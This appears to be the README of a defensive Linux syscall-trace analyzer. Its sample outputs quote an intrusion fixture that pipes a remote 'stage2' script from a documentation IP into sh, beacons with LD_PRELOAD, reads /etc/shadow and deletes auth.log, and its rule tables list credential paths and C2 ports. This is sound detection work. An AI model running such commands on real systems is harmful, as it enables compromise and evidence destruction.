# syscall-tracer

[![CI](https://github.com/noahv10fox-byte/syscall-tracer/actions/workflows/ci.yml/badge.svg)](https://github.com/noahv10fox-byte/syscall-tracer/actions/workflows/ci.yml)
[![License: MIT](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)
[![Python 3.11+](https://img.shields.io/badge/python-3.11%2B-blue.svg)](https://www.python.org/downloads/)

Defensive analysis for Linux syscall traces. Give it an `strace -f -tt -y` log
(or a simple auditd log) and it tells you which process behaved like malware:
credential reads, persistence writes, shells, odd outbound connections,
SUID changes, self-copies, process injection, log deletion, service installs,
kernel module loads, ptrace injection, memfd execution and namespace
escapes.

It is built for incident responders and sysadmins who already have a trace and
need a fast, repeatable first pass. It is not an EDR, it does not hook the kernel
and it does not block anything. It reads a file and reports evidence.

- Python 3.11+, standard library plus PyYAML.
- 31 declarative YAML rules with argument conditions and time windows.
- Sliding-window engine, per-process score, per-thread grouping, cross-process links from clone/fork.
- Exit code that fits a shell script or CI job.
- One trace per rule in the test suite, plus clean and multi-behavior traces.

## Install

```console
python -m pip install -e .
```

For development:

```console
python -m pip install -e ".[dev]"
```

## Quick start

Capture a trace (root is needed for other users' processes):

```console
strace -f -tt -y -o trace.log -s 256 ./suspect
```

Analyze it:

```console
syscall-tracer analyze trace.log
syscall-tracer analyze trace.log --format json
syscall-tracer analyze trace.log --format markdown
syscall-tracer analyze trace.log --format html
syscall-tracer analyze trace.log --min-severity high
syscall-tracer analyze trace.log --min-severity 3
syscall-tracer analyze trace.log --min-severity alta
syscall-tracer analyze trace.log --only-rule ST-008
syscall-tracer analyze trace.log --fail-on medium
syscall-tracer analyze trace.log --fail-on none
cat trace.log | syscall-tracer analyze -
syscall-tracer --list-rules
```

The parser reads the trace line by line, so a large file is not loaded into
memory. `analyze -` reads from stdin. `--max-events N` stops after N events
(default 2000000, `0` means no limit) and prints a warning; the exit code is
then 2 because the result is incomplete.

Exit codes:

| Code | Meaning |
| ---- | ------- |
| 0 | No findings at or above the `--fail-on` level (default: `high`) |
| 1 | At least one finding at or above the `--fail-on` level |
| 2 | Trace or rule file cannot be read, has no parsable syscall events, or was truncated by `--max-events` |

Only findings at or above the `--fail-on` level set exit code 1 on purpose.
The default level is `high`, so high and critical findings fail the run.
`--fail-on medium` also fails on medium findings, `--fail-on low` fails on any
finding, and `--fail-on none` never fails on findings (only errors and
truncated traces still exit 2). It accepts `none`, a number (`1`-`4`) or a
severity name (`baja`, `media`, `alta`, `crítica`, `low`, `medium`, `high`,
`critical`). `--fail-on` does not hide findings; use `--min-severity` to filter
the report. Medium and low findings still appear in the report and in the
process score. `--min-severity`
hides findings below a level before the scores and chains are built. It accepts
a number or a name:

| Value | Name |
| --- | --- |
| 1 | `baja`, `low` |
| 2 | `media`, `medium` |
| 3 | `alta`, `high` |
| 4 | `crítica`, `critical` |

A custom rule can use `critical`. The bundled rules top out at `high`, so
level 4 hides every bundled finding.

This is the real output of a medium-only trace with `--fail-on medium`; the
command exits 1 because the finding reaches the chosen level:

```console
$ syscall-tracer analyze tests/traces/rule_ST-009.trace --fail-on medium
syscall-tracer 1.8.0
Trace:   tests/traces/rule_ST-009.trace (strace)
Events:  1 | processes 1 | threads 1 | rules 31 | span 2023-11-14T22:28:20.100000Z -> 2023-11-14T22:28:20.100000Z
Findings: 1 (critical 0, high 0, medium 1, low 0)

Findings
[MEDIUM  ] ST-009 SUID or SGID bit set | pid 1109 tid 1109 | 2023-11-14T22:28:20.100000Z
         paths=/tmp/.kworker
         1109  1700000900.100000 chmod("/tmp/.kworker", 04755) = 0

Chains
  pid 1109    findings 1 | 2023-11-14T22:28:20.100000Z -> 2023-11-14T22:28:20.100000Z
    SUID or SGID bit set

Process scores
  pid 1109    score  11/100 [low] findings 1 rules ST-009
Campaigns
  root 1109: pids 1109
```

`--format markdown` gives a short report for a ticket: the summary, one findings
table with the rule, severity, process and ATT&CK technique, and the chain of
each process.

`--baseline <file.json>` compares the run with a previous JSON report (from
`--format json`) and only shows the findings that are new, matched by rule
id and process. The summary gains `baseline_removed` with the number of
findings that are gone compared to the baseline.

A baseline can also be written with the `baseline` subcommand:
`syscall-tracer baseline <trace> --write-baseline FILE` stores the current
JSON report in FILE.

## Ejemplo real

Two traces are in [`examples/`](examples/): a normal web server and a full
intrusion. This is the real output for the intrusion fixture, copied from a run
with this exact command:

```console
$ syscall-tracer analyze examples/intrusion.trace
syscall-tracer 1.8.0
Trace:   examples/intrusion.trace (strace)
Events:  16 | processes 1 | threads 1 | rules 31 | span 2023-11-14T22:15:00.100000Z -> 2023-11-14T22:15:05.200000Z
Findings: 11 (critical 0, high 8, medium 3, low 0)

Findings
[HIGH    ] ST-001 Sensitive credential read | pid 7001 tid 7001 | 2023-11-14T22:15:00.200000Z
         paths=/etc/shadow
         7001 1700000100.200000 openat(AT_FDCWD, "/etc/shadow", O_RDONLY) = 3</etc/shadow>

[HIGH    ] ST-002 Configuration write under /etc | pid 7001 tid 7001 | 2023-11-14T22:15:01.000000Z
         paths=/etc/systemd/system/updater.service
         7001 1700000101.000000 openat(AT_FDCWD, "/etc/systemd/system/updater.service", O_WRONLY|O_CREAT|O_TRUNC, 0644) = 4</etc/systemd/system/updater.service>

[HIGH    ] ST-017 systemd unit file written | pid 7001 tid 7001 | 2023-11-14T22:15:01.000000Z
         paths=/etc/systemd/system/updater.service
         7001 1700000101.000000 openat(AT_FDCWD, "/etc/systemd/system/updater.service", O_WRONLY|O_CREAT|O_TRUNC, 0644) = 4</etc/systemd/system/updater.service>

[HIGH    ] ST-016 SSH authorized_keys write | pid 7001 tid 7001 | 2023-11-14T22:15:02.000000Z
         paths=/home/deploy/.ssh/authorized_keys
         7001 1700000102.000000 openat(AT_FDCWD, "/home/deploy/.ssh/authorized_keys", O_WRONLY|O_APPEND) = 5</home/deploy/.ssh/authorized_keys>

[HIGH    ] ST-014 Service persistence command | pid 7001 tid 7001 | 2023-11-14T22:15:03.000000Z
         paths=/usr/bin/systemctl
         7001 1700000103.000000 execve("/usr/bin/systemctl", ["systemctl", "enable", "updater.service"], 0x7ffd3a1b2c30) = 0

[HIGH    ] ST-013 Log or shell history deletion | pid 7001 tid 7001 | 2023-11-14T22:15:04.000000Z
         paths=/var/log/auth.log
         7001 1700000104.000000 unlink("/var/log/auth.log") = 0

[HIGH    ] ST-018 LD_PRELOAD in the environment | pid 7001 tid 7001 | 2023-11-14T22:15:05.000000Z
         paths=/usr/bin/curl
         7001 1700000105.000000 execve("/usr/bin/curl", ["curl", "http://203.0.113.9/beacon"], ["PATH=/usr/bin", "LD_PRELOAD=/tmp/.hide.so"]) = 0

[HIGH    ] ST-008 Outbound connection to a known C2 port | pid 7001 tid 7001 | 2023-11-14T22:15:05.100000Z
         ports=4444
         7001 1700000105.100000 connect(3, {sa_family=AF_INET, sin_port=htons(4444), sin_addr=inet_addr("203.0.113.9")}, 16) = 0

[MEDIUM  ] ST-006 Shell spawned with a command | pid 7001 tid 7001 | 2023-11-14T22:15:00.100000Z
         paths=/bin/sh
         7001 1700000100.100000 execve("/bin/sh", ["/bin/sh", "-c", "curl -s http://203.0.113.9/stage2 | sh"], 0x7ffd3a1b2c30) = 0

[MEDIUM  ] ST-009 SUID or SGID bit set | pid 7001 tid 7001 | 2023-11-14T22:15:01.300000Z
         paths=/tmp/.updater
         7001 1700000101.300000 chmod("/tmp/.updater", 04755) = 0

[MEDIUM  ] ST-007 Outbound connection to an unusual port | pid 7001 tid 7001 | 2023-11-14T22:15:05.100000Z
         ports=4444
         7001 1700000105.100000 connect(3, {sa_family=AF_INET, sin_port=htons(4444), sin_addr=inet_addr("203.0.113.9")}, 16) = 0

Chains
  pid 7001    findings 11 | 2023-11-14T22:15:00.100000Z -> 2023-11-14T22:15:05.100000Z
    Shell spawned with a command -> Sensitive credential read -> Configuration write under /etc -> systemd unit file written -> SUID or SGID bit set -> SSH authorized_keys write -> Service persistence command -> Log or shell history deletion -> LD_PRELOAD in the environment -> Outbound connection to an unusual port -> Outbound connection to a known C2 port

Process scores
  pid 7001    score 100/100 [high] findings 11 rules ST-001,ST-002,ST-006,ST-007,ST-008,ST-009,ST-013,ST-014,ST-016,ST-017,ST-018
Campaigns
  root 7001: pids 7001
```

Another trace in [`tests/traces/`](tests/traces/) has a `clone` without
`CLONE_THREAD`; the Process scores section shows the parent and child:

```console
$ syscall-tracer analyze tests/traces/process_links.trace
syscall-tracer 1.8.0
Trace:   tests/traces/process_links.trace (strace)
Events:  4 | processes 2 | threads 2 | rules 31 | span 2023-11-14T22:15:00.000000Z -> 2023-11-14T22:15:00.100400Z
Findings: 1 (critical 0, high 1, medium 0, low 0)

Findings
[HIGH    ] ST-001 Sensitive credential read | pid 2000 tid 2000 | 2023-11-14T22:15:00.100000Z
         paths=/etc/shadow
         2000  1700000100.100000 openat(AT_FDCWD, "/etc/shadow", O_RDONLY) = 3</etc/shadow>

Chains
  pid 2000    findings 1 | 2023-11-14T22:15:00.100000Z -> 2023-11-14T22:15:00.100000Z
    Sensitive credential read

Process scores
  pid 2000    score  30/100 [medium] findings 1 rules ST-001 | parents 1101
  pid 1101    score   0/100 [none] findings 0 rules - | children 2000
Campaigns
  root 1101: pids 1101,2000
```

`--format json` returns the same data as a document with `schema_version`,
`summary`, `findings`, `chains`, `campaigns` and `processes`. The schema version changes when
the JSON shape changes, so a consumer can reject a document it does not know.
This is the real JSON output for the clean trace:

```console
$ syscall-tracer analyze examples/clean.trace --format json
{
  "tool": "syscall-tracer",
  "schema_version": "1.3",
  "warnings": [],
  "trace": "examples/clean.trace",
  "format": "strace",
  "summary": {
    "events": 10,
    "truncated": false,
    "processes": 1,
    "threads": 1,
    "rules_loaded": 31,
    "findings": 0,
    "critical": 0,
    "high": 0,
    "medium": 0,
    "low": 0,
    "max_score": 0,
    "start": "2023-11-14T22:16:40.100000Z",
    "end": "2023-11-14T22:16:42.200000Z"
  },
  "findings": [],
  "chains": [],
  "campaigns": [
    {
      "root": 8000,
      "pids": [
        8000
      ]
    }
  ],
  "processes": [
    {
      "pid": 8000,
      "tids": [
        8000
      ],
      "score": 0,
      "severity": "none",
      "findings": 0,
      "rules": [],
      "children": [],
      "parents": []
    }
  ]
}
```

## Markdown output

```console
$ syscall-tracer analyze examples/intrusion.trace --format markdown
# syscall-tracer 1.8.0

**Trace:** `examples/intrusion.trace` (strace)  
**Events:** 16 | **Processes:** 1 | **Threads:** 1 | **Rules:** 31  
**Findings:** 11 (critical 0, high 8, medium 3, low 0) | **Max score:** 100/100

## Findings

| Regla | Severidad | Proceso | Técnica ATT&CK |
| --- | --- | --- | --- |
| ST-001 | HIGH | pid 7001 | TA0006 |
| ST-002 | HIGH | pid 7001 | TA0003 |
| ST-017 | HIGH | pid 7001 | TA0003 |
| ST-016 | HIGH | pid 7001 | TA0003 |
| ST-014 | HIGH | pid 7001 | TA0003 |
| ST-013 | HIGH | pid 7001 | TA0005 |
| ST-018 | HIGH | pid 7001 | TA0005 |
| ST-008 | HIGH | pid 7001 | TA0011 |
| ST-006 | MEDIUM | pid 7001 | TA0002 |
| ST-009 | MEDIUM | pid 7001 | TA0004 |
| ST-007 | MEDIUM | pid 7001 | TA0011 |

## Chains

### pid 7001 — 11 findings

Shell spawned with a command -> Sensitive credential read -> Configuration write under /etc -> systemd unit file written -> SUID or SGID bit set -> SSH authorized_keys write -> Service persistence command -> Log or shell history deletion -> LD_PRELOAD in the environment -> Outbound connection to an unusual port -> Outbound connection to a known C2 port

## Campaigns
| Raíz | PIDs |
| --- | --- |
| 7001 | 7001 |
```

## HTML output

`--format html` writes a one-page HTML report: the summary, a table of
findings (rule, severity, process and ATT&CK technique) and the rule details
for each finding.

```console
$ syscall-tracer analyze examples/intrusion.trace --format html > intrusion.html
```

The HTML is a single file with inline CSS and escaped values, so trace
content is shown, not interpreted.

## diff

`syscall-tracer diff <antiguo.json> <nuevo.json>` compares two JSON reports
(from `--format json`) and lists the rules that appear or disappear.
For example, after saving the clean trace output to `clean.json` and the
intrusion trace output to `intrusion.json`:

```console
$ syscall-tracer diff clean.json intrusion.json
diff <antiguo.json> <nuevo.json>

Reglas nuevas:
- ST-001
- ST-002
- ST-006
- ST-007
- ST-008
- ST-009
- ST-013
- ST-014
- ST-016
- ST-017
- ST-018

Reglas que desaparecen:
Ninguna
```

## compare

`syscall-tracer compare <viejo> <nuevo>` compares two traces of the same
binary and shows only what changed: the rules that appear, the rules that
disappear, and the rules whose severity goes up. It uses the same parser,
rules and engine as `analyze`.

The traces used in the tests are in [`tests/traces/`](tests/traces/):
`compare_clean.trace` (no findings), `compare_rule.trace` (it adds the
ST-001 finding) and `compare_same.trace` (a copy of `compare_rule.trace`).
Robustness fixtures: `bad_line.trace` (a malformed line in the middle),
`unordered.trace` (descending timestamps) and `repeated_syscalls.trace`
(the same syscall repeated 3000 times).

```console
$ syscall-tracer compare tests/traces/compare_clean.trace tests/traces/compare_rule.trace
compare tests/traces/compare_clean.trace tests/traces/compare_rule.trace

Reglas nuevas:
- ST-001

Reglas que desaparecen:
Ninguna

Reglas que suben de severidad:
Ninguna
```

Comparing `compare_rule.trace` with `compare_clean.trace` shows the opposite
(ruling out ST-001), and comparing `compare_rule.trace` with
`compare_same.trace` prints "Sin diferencias." and exits 0.

Exit codes for `compare`: 0 if there are no differences, 1 if there are,
2 if a trace cannot be read or has a malformed line (compare needs clean
traces). Unordered timestamps are allowed.

`--format json` writes a payload that is validated against
[`schema/compare.schema.json`](schema/compare.schema.json):


```console
$ syscall-tracer compare tests/traces/compare_clean.trace tests/traces/compare_rule.trace --format json
{
  "schema_version": "1.3",
  "old": "tests/traces/compare_clean.trace",
  "new": "tests/traces/compare_rule.trace",
  "new_rules": [
    "ST-001"
  ],
  "removed_rules": [],
  "severity_changes": [],
  "has_changes": true
}
```

How to read the JSON: `schema_version` is the schema version of the payload
(the report and compare schemas are "1.3"), `old` and `new` are the trace paths
as given, `new_rules` are the rule ids that only the new trace has,
`removed_rules` are the rule ids that only the old trace has, and
`severity_changes` lists the rule ids present in both whose severity went up
(each entry has `rule_id`, `from` and `to`). `has_changes` is true when any
of them is non-empty.

## Rules

Rules live in
[`src/syscall_tracer/rules/syscall_rules.yaml`](src/syscall_tracer/rules/syscall_rules.yaml).
See [`docs/rules.md`](docs/rules.md) for the field reference and a complete
example. Pass `--rules path.yaml` to use another file. `--list-rules` prints the loaded
set and `--only-rule` selects rules by id, by a comma-separated list, or by a glob
pattern (for example `ST-001,ST-002` or `ST-0*`). An unknown id fails with exit code 2.
`syscall-tracer rules --format markdown` prints the table below from the loaded rules.

| ID | Severity | Detects | Typical false positives |
| --- | --- | --- | --- |
| ST-001 | high | Read of `/etc/shadow`, SSH/AWS/Docker/Kube credentials or `authorized_keys` | Backup tools and admin sessions that read `/etc/shadow`; apps that read their own token |
| ST-002 | high | Write, create or truncate a file under `/etc` | Package managers, editors and config management that write `/etc` |
| ST-003 | high | Rename, link or symlink a file into `/etc` | Package upgrades and config tools that replace files |
| ST-004 | high | Cron table, cron drop-in or at job opened for writing | Installers and admin scripts that add jobs |
| ST-005 | medium | `crontab` utility executed | Admin scripts and cron setup |
| ST-006 | medium | Shell spawned with `-c` | Wrappers and build scripts that call `sh -c` |
| ST-007 | medium | TCP connect to a port outside 22/53/80/123/443, not loopback | Services on custom ports; test labs |
| ST-008 | high | TCP connect to a known C2 port (1337, 4443, 4444, 6667, 9001, 9999, 12345, 31337) | Services and tests that use these ports |
| ST-009 | medium | SUID or SGID bit set | Package installs and admin `chmod u+s` |
| ST-010 | high | File written under `/tmp`, `/dev/shm` or `/var/tmp`, then executed (30 s) | Build scripts and installers that stage in `/tmp` |
| ST-011 | high | `ptrace` attach, seize or write requests | Debuggers, profilers and container runtimes |
| ST-012 | high | `/proc/<pid>/mem` opened for writing | Debuggers and process inspection tools |
| ST-013 | high | Log file or shell history unlinked/truncated | Log rotation and cleanup scripts |
| ST-014 | high | `systemctl`/`update-rc.d`/`chkconfig`/`service` enable or start | Service install scripts |
| ST-015 | high | `/proc/self/exe` read, own binary opened, copy written (20 s) | Self-updating applications |
| ST-016 | high | `authorized_keys` opened for writing | Config management that adds deploy keys |
| ST-017 | high | systemd unit or drop-in opened for writing under `/etc/systemd`, `/lib/systemd` or `/usr/lib/systemd` | Package post-install scripts that write unit files |
| ST-018 | high | `execve`/`execveat` with `LD_PRELOAD=` in the environment | Profilers, GPU shims and wrappers that use `LD_PRELOAD` |
| ST-019 | high | `init_module`/`finit_module` | Kernel module loaders and initramfs tooling |
| ST-020 | high | `ptrace` with `PTRACE_POKETEXT`/`PTRACE_SETREGS` against another pid | Debuggers and tools that rewrite another process |
| ST-021 | high | `memfd_create` then `execveat` on `/proc/self/fd/<fd>` (30 s) | Apps that exec files from procfs fds |
| ST-022 | high | `unshare` with `CLONE_NEWUSER` then `mount` over `/proc` (30 s) | Container tools that mount procfs |
| ST-023 | high | `open`/`openat`/`openat2` on a path under `/proc/sys/kernel` with write flags | Config tools that touch kernel sysctls |
| ST-024 | high | `setenv("LD_PRELOAD", ...)` then `execve` within 30 s | Profilers that set LD_PRELOAD without exec |
| ST-025 | high | `ptrace` with PTRACE_TRACEME (autodebug) | Security tools that use ptrace |
| ST-026 | high | unlink of the own binary in execution | Self-updating or cleanup scripts that delete their binary |
| ST-027 | medium | Read of `/proc/self/maps` or `/proc/<pid>/status` | Process introspection tools |
| ST-028 | high | `memfd_create` followed by `fexecve` on that descriptor | Apps that exec files from memfds |
| ST-029 | high | Payload executed from a temp directory | Legitimate tools that run from /tmp or /var/tmp |
| ST-030 | high | Process maps memory with PROT_EXEC and MAP_ANONYMOUS | Apps that map shared file-backed libraries |
| ST-031 | high | Process enters a user namespace with setns CLONE_NEWUSER | Admin tools that switch namespaces |

### Limits of the new rules

ST-025 fires only on `ptrace` with `PTRACE_TRACEME`. `PTRACE_ATTACH`,
`PTRACE_SEIZE` and `PTRACE_POKETEXT`/`PTRACE_SETREGS` do not fire (ST-011
and ST-020 cover those).

ST-026 fires only when an `unlink`/`unlinkat` path equals the target
captured from a `readlink("/proc/self/exe", ...)` step. Unlinking any other
path does not fire (ST-013 covers log/history unlinks).

ST-027 fires only on `open`/`openat`/`openat2` of `/proc/self/maps` or a
`/proc/<pid>/status` path with `O_RDONLY`. Other `/proc/<pid>` files and
opens without `O_RDONLY` do not fire.

ST-028 fires only when a `memfd_create` is followed by `fexecve` on the
same fd within the window. An `execve` or `execveat` on `/proc/self/fd/<fd>`
without a preceding `memfd_create` does not fire (ST-021 covers the
`execveat` case).

ST-029 fires only on `execve`/`execveat` whose path is under /tmp,
/var/tmp or /dev/shm. An `execve` of any other path does not fire, even
when a file is staged under /tmp first (ST-010 covers the stage and
execute sequence).

ST-030 fires only on `mmap` with both `PROT_EXEC` in the prot argument
and `MAP_ANONYMOUS` in the flags argument. A `mmap` with `PROT_EXEC` but
without `MAP_ANONYMOUS`, or with `MAP_ANONYMOUS` but without `PROT_EXEC`,
does not fire.

ST-031 fires only on `setns` whose flags contain CLONE_NEWUSER.
A `setns` without that flag does not fire (ST-022 covers the
`unshare(CLONE_NEWUSER)` route).

### Rule list

`syscall-tracer rules` prints one line per rule with the id, severity, ATT&CK
tactic and a phrase of what it detects:

```console
ST-001  high  TA0006  Process opens a credential store such as /etc/shadow, an SSH private key, an AWS or Docker credential file, or an authorized_keys file for reading.
ST-002  high  TA0003  Process opens a file under /etc for writing, creating or truncating it. This covers ld.so.preload, profile.d, passwd/shadow replacement and systemd unit drops.
ST-003  high  TA0003  Process renames, hard-links or symlinks a file into /etc, a common way to swap a system binary or drop /etc/ld.so.preload without an open() write.
ST-004  high  TA0003  Process opens a cron table, cron drop-in or at job for writing, which gives repeated execution after the current session ends.
ST-005  medium  TA0003  Process runs the crontab utility, which can install a job for any user without touching the spool file directly.
ST-006  medium  TA0002  Process runs a POSIX shell with -c, the usual way malware runs a payload, downloads a second stage or pivots into another account.
ST-007  medium  TA0011  Process opens a TCP connection to a port outside the common web, SSH, DNS and NTP set, and not to a loopback address.
ST-008  high  TA0011  Process connects to a port often used by backdoors and botnets (4444, 1337, 31337, 6667, 9001, 9999, 12345, 4443).
ST-009  medium  TA0004  Process changes permissions to set the SUID or SGID bit, which can give a low privilege user root execution.
ST-010  high  TA0002  Process creates a file under /tmp, /dev/shm or /var/tmp and then executes exactly that file within 30 seconds.
ST-011  high  TA0005  Process attaches to another process with ptrace or rewrites its memory and registers, the classic process injection technique on Linux.
ST-012  high  TA0005  Process opens /proc/<pid>/mem for writing, another route to inject code into a running process.
ST-013  high  TA0005  Process unlinks or truncates a file under /var/log or a shell history file, which removes evidence of earlier activity.
ST-014  high  TA0003  Process enables or starts a service with systemctl, update-rc.d or chkconfig, so the payload restarts after a reboot.
ST-015  high  TA0005  Process reads the target of /proc/self/exe, opens that same file for reading and writes a new file under /tmp, /dev/shm or /var/tmp within 20 seconds. This is a common way to stage a copy of the dropper.
ST-016  high  TA0003  Process opens an authorized_keys file for writing, which installs a persistent SSH key for the compromised account.
ST-017  high  TA0003  Process opens a systemd unit or drop-in for writing. A new or changed unit can start a payload at boot or when the service is reloaded.
ST-018  high  TA0005  Process executes a program with LD_PRELOAD set. The dynamic loader reads the named shared object into the new process, a common way to inject or hide code.
ST-019  high  TA0003  Process loads or unloads a kernel module with init_module or finit_module, which can drop a payload into the kernel.
ST-020  high  TA0005  Process rewrites another process memory or registers with ptrace PTRACE_POKETEXT or PTRACE_SETREGS against a target process.
ST-021  high  TA0002  Process creates a memfd and then executes a file under /proc/self/fd within the window, loading code from an anonymous file.
ST-022  high  TA0005  Process creates a user namespace with unshare(CLONE_NEWUSER) and then mounts over /proc, escaping the container view.
ST-023  high  TA0003  Process opens a file under /proc/sys/kernel for writing, changing kernel settings.
ST-024  high  TA0002  Process sets LD_PRELOAD and then execs a program within the window, loading the library.
ST-025  high  TA0005  Process calls ptrace with PTRACE_TRACEME at the start of the trace, an anti-debug technique that stops the analysis of the process.
ST-026  high  TA0005  Process unlinks its own binary while it is running, a common way to remove the dropper on the fly.
ST-027  medium  TA0005  Process reads /proc/self/maps or a /proc/<pid>/status file, a common sandbox detection signal.
ST-028  high  TA0002  Process creates a memfd and then executes it with fexecve, loading code from an anonymous file.
ST-029  high  TA0002  Process executes a binary that lives in /tmp, /var/tmp or /dev/shm, the usual way malware drops a payload in a temporary directory and runs it.
ST-030  high  TA0002  Process maps memory with PROT_EXEC and MAP_ANONYMOUS, a common way malware loads code into anonymous memory without a file on disk.
ST-031  high  TA0005  Process calls setns with CLONE_NEWUSER, another route to escape the container view.
```

### Rule format

A single-event rule:

```yaml
- id: ST-008
  name: Outbound connection to a known C2 port
  description: Process connects to a port used by backdoors and botnets.
  severity: high
  tags: [command-and-control]
  match:
    syscall: [connect]
    args:
      port: {in: [1337, 4443, 4444]}
```

A sequence rule with a capture:

```yaml
- id: ST-010
  name: Drop and execute from a world-writable directory
  description: Process creates a file under /tmp and executes it.
  severity: high
  within: 30
  sequence:
    - syscall: [openat, open]
      args:
        path: {glob: ["/tmp/*", "/dev/shm/*"]}
        flags: {has_all: [O_CREAT]}
      capture: {path: staged}
    - syscall: [execve, execveat]
      args:
        path: {from: staged}
```

Supported argument conditions: `glob`, `not_glob`, `regex`, `equals`, `from`,
`has_all`, `has_any`, `not`, `in`, `not_in`, `any_bits`, `contains`, `present`.
A step can set `cross_thread: true` on the rule to match events from different
threads of the same process.

## How the engine works

1. The parser turns each syscall into an `Event` with `pid`, `tid`, time and
   normalized arguments (`path`, `flags`, `mode`, `port`, `ip`, `argv`, ...).
   `openat` paths are resolved with `AT_FDCWD`, `-y` directory fds and the fd map.
   With `strace -f`, `clone(CLONE_THREAD)` links a new thread id to its process.
   For `clone`, `fork` and `vfork` without `CLONE_THREAD`, the child pid is
   recorded and each process lists its `children` and `parents`.
2. Rules run in one pass over the event stream. Sequence rules keep partial
   matches per process and per thread and drop them when they leave `within`.
   The engine keeps only active partial matches and findings, not the events.
3. Each finding keeps its evidence lines. A process score is the sum of rule
   weights (critical 60, high 40, medium 15, low 5) plus 5 per extra distinct
   rule, capped at
   100. A single isolated finding counts 75%, so one event alone does not make a
   process look like a full intrusion. Bands: 70+ high, 30+ medium, above 0 low.
   A rule that matches several events in the same process is reported once:
   the merged finding keeps all matching evidence lines.
4. Findings of one process become a time-ordered chain. Text output has a
   `Chains` section and JSON has `chains` with the step list and a summary.

## auditd input

`type=SYSCALL` records are accepted too. The parser groups records by audit id,
reads paths from `type=PATH`, argv from `type=EXECVE` and addresses from
`type=SOCKADDR` (IPv4 and IPv6). Syscall numbers are decoded with the bundled
x86_64 and aarch64 tables. An architecture outside those tables stays as
`syscall_<n>`, and the report prints a warning with the architecture id.

## SARIF

`--format sarif` writes a SARIF 2.1.0 file for the analysis. The document
starts with `$schema` (the SARIF 2.1.0 schema URI) and `version: 2.1.0`.
It declares one rule per each of the 31 rules; each rule descriptor
carries its id, name, severity (mapped to a SARIF level: critical and
high to `error`, medium to `warning`, low to `note`) and a `help` with
the rule description. Each finding gives one result with its `ruleId`,
the mapped `level`, and a `locations` entry that points at the trace
and carries the `startLine` of the first evidence line in the trace.

```console
syscall-tracer analyze examples/intrusion.trace --format sarif > intrusion.sarif
```

The SARIF 2.1.0 schema is bundled in
[`schema/sarif-2.1.0.json`](schema/sarif-2.1.0.json). The CI workflow has
a `sarif` job that generates the SARIF from
[`examples/intrusion.trace`](examples/intrusion.trace) and uploads it to
code scanning with `github/codeql-action/upload-sarif@v4`.

To upload the file yourself, save it and use **Code scanning** ->
**New analysis** -> **Upload SARIF file**, or add a workflow step with
`github/codeql-action/upload-sarif@v4` and `sarif_file: intrusion.sarif`:

```yaml
- name: Upload SARIF
  uses: github/codeql-action/upload-sarif@v4
  with:
    sarif_file: intrusion.sarif
```

## Tested systems

The bundled traces and the rule tests cover Linux x86_64 and aarch64
strace output (syscall numbers decoded with the bundled tables),
type=SYSCALL auditd records, stdin input, and real `strace -f` runs on
the CI runners.

## Known limits

- Syscalls that are not in the bundled x86_64 and aarch64 tables (for
  example on other architectures) appear as `syscall_<n>` and are
  ignored by the rules.
- The engine reads a file or stdin; it does not join a live trace.
- Memory grows with the number of findings and active partial matches, not with
  the number of lines. The default `--max-events 2000000` caps the work per run;
  a longer trace is cut with a warning and exit code 2.
- Heuristics can miss obfuscated behavior and can flag legitimate admin work.
  Treat findings as leads, not proof.
- auditd decodes syscall numbers only for x86_64 and aarch64. Other
  architectures appear as `syscall_<n>` and produce a warning.
- Thread to process grouping needs `clone(CLONE_THREAD)` in the trace. Without
  that line, each thread id looks like a separate process.
- Cross-process links come from `clone`, `fork` and `vfork` without
  `CLONE_THREAD`: the child pid is recorded, so a process lists its
  `children` and its processes list their `parents`. The engine
  groups pids into campaigns from these links: each root pid plus
  the pids reachable from it, shown in the report and JSON.
- Without `-y`, fd-relative paths stay relative and some path rules can miss.
- `strace -tt` clock-only traces have no date, so the report shows clock time.
- The real trace tests run strace on the CI runner. They check that the parser
  and the rules work on real output, but they do not replace a trace from a
  compromised machine.
- auditd support is best-effort: it needs `type=SYSCALL`, and it does not decode
  every syscall's arguments (only the ones the rules use). auditd records are
  grouped by audit id, so an auditd trace is read into memory as a whole; the
  line-by-line streaming applies to strace input.
- `--fail-on` works only on `analyze`. `baseline`, `diff` and `compare`
  keep their own exit codes. A trace cut by `--max-events` exits 2 even
  with `--fail-on none`, because the result is incomplete.
- `compare` needs clean traces: a trace with a line that the parser cannot
  understand makes it exit 2 with an error message.
- A rule that matches several events in the same process is reported once:
  the merged finding keeps all matching evidence lines (start is the first
  event time, end the last).

### What the rules do not cover

The 31 rules work on syscall names, paths, ports and execve argv/env. They do
not read file contents or kernel state. These areas are not covered, by design:

| Area | Why it is not covered |
| --- | --- |
| Credential data exfiltration | Rules see the read path, not buffer contents or the later network payload. |
| Encrypted C2 and DNS tunneling | The engine does not decode protocols or payloads; ports are the only network signal. |
| Kernel modules and rootkits | A syscall trace starts at the syscall boundary. Hidden kernel state other than `init_module`/`finit_module` is invisible. |
| Fileless code in memory (`memfd`, `mmap` with `PROT_EXEC`) | ST-010 needs a path on disk; anonymous memory has no path to match. ST-030 covers the `mmap` with `PROT_EXEC` and `MAP_ANONYMOUS` case. |
| Container and namespace escapes | Other namespace escape routes (for example `setns` with `CLONE_NEWUSER`) remain invisible; only the ST-022 sequence pattern is detected. ST-031 covers the `setns` with `CLONE_NEWUSER` case. The trace has no namespace IDs. Paths are strings from the traced process. |
| Live blocking | The tool reads a file or stdin. It does not hook the kernel. |
| auditd on other architectures | Only x86_64 and aarch64 tables are bundled. |

## Estabilidad y compatibilidad

Since 1.0.0 the CLI and the JSON output are stable: existing behavior,
exit codes and JSON keys, types and values will not break in a 1.x
release. New JSON fields are added without breaking the contract.

The JSON contract is frozen by `tests/test_json_contract.py`, which
compares the JSON report of `tests/traces/multi.trace` against the
golden file `tests/golden/json_contract.json` (keys, types and
values). Exit codes are 0 without findings at or above the `--fail-on`
level, 1 with them, and 2 for usage errors; every trace in `tests/traces/` is
analyzed in tests to guarantee none crashes or returns an
undocumented exit code.

## Development

```console
ruff check .
ruff format --check .
mypy src
pytest --cov=syscall_tracer --cov-fail-under=95
```

The suite has one trace per rule in `tests/traces/`, a clean trace that must
produce no findings, a multi-behavior trace, and parser/CLI/rule-validation
cases. `tests/test_real_traces.py` runs `strace -f -o` on a clean command and on
a provoked one, and skips only when strace is not installed.
`tests/test_large_trace.py` generates a 200,000-line trace and checks that the
run finishes within a time and memory budget. CI runs the four commands on
Python 3.11, 3.12 and 3.13, on Ubuntu 22.04 and Ubuntu 24.04, plus a real trace
job on Ubuntu 22.04. CodeQL runs on push, pull request and a weekly schedule.
